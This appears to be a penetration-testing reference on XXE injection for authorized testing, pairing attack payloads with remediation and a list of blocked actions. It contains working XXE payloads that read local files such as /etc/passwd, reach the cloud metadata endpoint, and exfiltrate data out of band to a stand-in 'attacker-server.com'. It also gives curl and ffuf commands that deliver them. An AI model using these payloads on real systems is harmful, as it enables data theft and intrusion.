# XXE (XML External Entity) Injection

| Attribute | Value |
|---|---|
| **OWASP Top 10 2021** | A05 — Security Misconfiguration |
| **CWE** | CWE-611 — Improper Restriction of XML External Entity Reference |
| **Severity** | High to Critical |
| **Category** | Server-Side / Input Validation |

## Overview

XML External Entity (XXE) Injection occurs when XML input containing a reference to an external entity is processed by a weakly configured XML parser. Attackers can exploit this to disclose internal files, perform SSRF, cause denial of service, or in some cases execute arbitrary code.

## XXE Types

### Classic (In-Band) XXE
The attacker receives the file content directly in the HTTP response. The XML parser processes the external entity and includes its contents in the output.

**Example payload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<root>&xxe;</root>
```

### Blind XXE
The attacker does not see the file content in the response. Data exfiltration happens through:
- **Out-of-band (OOB) exfiltration** — DNS/HTTP request to attacker-controlled server
- **Error-based extraction** — file content appears in error messages
- **Parameter entity injection** — using `%` parameter entities with external DTDs

**OOB exfiltration payload:**
```xml
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "file:///etc/hostname">
  <!ENTITY % callhome SYSTEM "http://attacker-server.com/?data=%xxe;">
  %callhome;
]>
<root>&xxe;</root>
```

### Error-Based XXE
File content is reflected in the error message returned by the parser.

**Example:**
```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
<root>test</root>
```

### SSRF via XXE
The external entity points to an internal network resource instead of a local file.

**Example:**
```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

## Detection

### Identify XML Endpoints
Look for functionality that processes XML data:

| Attack Surface | Example | Signs |
|---|---|---|
| **SOAP APIs** | `/api/soap`, `?wsdl` | `Content-Type: text/xml`, SOAP envelopes |
| **SVG Upload** | Avatar/profile image upload | SVG files are XML, rename to `.svg` to test |
| **Office Documents** | `.docx`, `.xlsx`, `.pptx` upload | ZIP archives containing XML, parser may surface entities |
| **RSS/Atom Feeds** | `/rss`, `/feed` | XML-based syndication formats |
| **XML-RPC** | `/xmlrpc.php` | WordPress, legacy APIs |
| **Custom XML APIs** | Any endpoint accepting `application/xml` | Check `Content-Type` or `Accept` headers |
| **WebDAV** | `/webdav/` | PROPFIND requests use XML bodies |

### Injection Test

Send a minimal XXE payload and observe the response:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<root>&xxe;</root>
```

**Variations to try:**
- HTML entities (`&#xxe;` instead of `&xxe;`)
- CDATA wrappers for binary files
- UTF-8 BOM prefix bypasses
- Different entity declaration positions (internal subset, external DTD)

## Tools

### Manual Testing with curl

```bash
# Classic XXE
curl -X POST https://target.com/api/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>'

# Blind XXE — OOB exfiltration
curl -X POST https://target.com/api/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname"><!ENTITY % callhome SYSTEM "http://attacker-server/?d=%xxe;">%callhome;]><root>test</root>'

# SSRF via XXE
curl -X POST https://target.com/api/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>'

# SVG upload — inject into SVG file
# Most SVG uploads accept SVG XML — replace the SVG content with:
```

### xxexploiter
If installed, xxexploiter helps generate and serve malicious DTDs for blind XXE:

```bash
xxexploiter server --host attacker-server.com --port 8888
```

Then craft a payload that references the hosted DTD.

### ffuf — XML Parameter Fuzzing
Fuzz XML parameters for hidden parsing points:

```bash
ffuf -w /usr/share/wordlists/xml_params.txt \
  -X POST \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><FUZZ>&xxe;</FUZZ>' \
  -u https://target.com/api/xml \
  -fs 200
```

## Internet Research

| Search Query | Purpose |
|---|---|
| `<product> XXE exploit` | Find product-specific XXE vulnerabilities |
| `<CVE-ID> XXE PoC` | Get proof-of-concept for a specific CVE |
| `XXE payload list` | OWASP/portswigger payload collections |
| `XXE bypass` | WAF/filter bypass techniques |
| `Blind XXE cheat sheet` | Blind XXE methodology |
| `<product> CVE-20XX-XXXX` | Recent disclosed XXE vulnerabilities |

### Reference Resources
- [PortSwigger XXE Cheat Sheet](https://portswigger.net/web-security/xxe)
- [OWASP XXE Prevention](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [PayloadsAllTheThings — XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)

## Safe Proof of Concept

Use non-sensitive files to demonstrate the vulnerability without causing harm:

```xml
<!-- Read /etc/hostname — reveals server hostname, not sensitive -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<root>&xxe;</root>
```

```xml
<!-- Read first 5 lines of /etc/passwd — non-sensitive user listing -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

```xml
<!-- Read a web-accessible harmless file -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/issue">
]>
<root>&xxe;</root>
```

## Evidence Collection

Capture the following for the report:

1. **The XML payload sent** — full request body
2. **The HTTP response** — showing file content reflected in the output
3. **For blind XXE**: server logs showing the callback (DNS/HTTP)
4. **Network capture** (optional) — `tcpdump` or Burp proxy logs

**Evidence template:**

```
--- Request ---
POST /api/endpoint HTTP/1.1
Host: target.com
Content-Type: application/xml
Content-Length: <length>

<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<root>&xxe;</root>

--- Response ---
HTTP/1.1 200 OK
Content-Type: application/xml

<response>srv-web-01</response>
```

## Evidence to Save

- Tool output → `$ENG_DIR/evidence/exploitation/xxe/<finding>.*`
- Screenshots (if applicable) → `$ENG_DIR/evidence/exploitation/screenshots/`
- Request/response pairs → `$ENG_DIR/evidence/exploitation/http/`

---

## Remediation

### Disable External Entities

| Language | Mechanism | Example |
|---|---|---|
| **PHP** | `libxml_disable_entity_loader(true)` (pre-PHP 8) | `$dom = new DOMDocument(); $dom->loadXML($xml, LIBXML_NOENT \| LIBXML_DTDLOAD);` — **avoid this** |
| **PHP 8+** | Default: external entities disabled by libxml2 2.9+ | Ensure `LIBXML_NOENT` is not used — it re-enables entity substitution |
| **Java (DOM/SAX)** | `DocumentBuilderFactory.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true)` | `dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);` |
| **Java (StAX)** | `XMLInputFactory.setProperty(XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false)` | `factory.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, "");` |
| **.NET** | `XmlReaderSettings.DtdProcessing = DtdProcessing.Prohibit` | `.XmlResolver = null;` |
| **Python** | `from lxml import etree; parser = etree.XMLParser(resolve_entities=False, no_network=True)` | `defusedxml` package recommended |
| **Python (xml.etree)** | Use `defusedxml` instead of stdlib | `from defusedxml.ElementTree import parse` |
| **Ruby** | Disable external entity expansion (`noent` off) | `Nokogiri::XML(input) { \|cfg\| cfg.nonet }` (avoid `XML::Parser::Options::NOENT`, which *enables* entity substitution) |
| **Go** | Disable external entities in XML decoder | `decoder.Strict = true; decoder.Entity = xml.HTMLEntity` |

### Input Validation
- Reject DOCTYPE declarations entirely where not needed
- Validate XML against a strict schema (XSD)
- Use JSON or other non-XML formats where possible

### Server-Level Protections
- Use the latest libxml2 (≥2.9.0 disables XXE by default for non-CLI usage)
- WAF rules to block DOCTYPE declarations in XML bodies
- Network egress filtering to prevent OOB exfiltration

## Stop Conditions
- Generic baseline — see `skills/pentest/references/shared-safety.md` §Generic Stop Conditions (pause on unexpected behavior, scope breach, or WAF/IDS trip).

## Blocked Actions

The following actions are **prohibited** during testing:

| Activity | Reason |
|---|---|
| Reading sensitive secrets/keys (e.g., `/etc/shadow`, SSH keys, database passwords, TLS certs) | Data loss / privacy violation |
| SSRF to internal production services (databases, admin panels, orchestration APIs) | Service disruption / lateral movement |
| Denial of Service via Billion Laughs attack (`<!ENTITY laugh "lolol...">` recursion) | System instability |
| Out-of-band exfiltration of sensitive customer data | Data breach |
| XXE to RCE (where PHP expect:// or other wrappers allow command execution) | System compromise |

> **Always obtain explicit authorization before any SSRF or OOB exfiltration test.**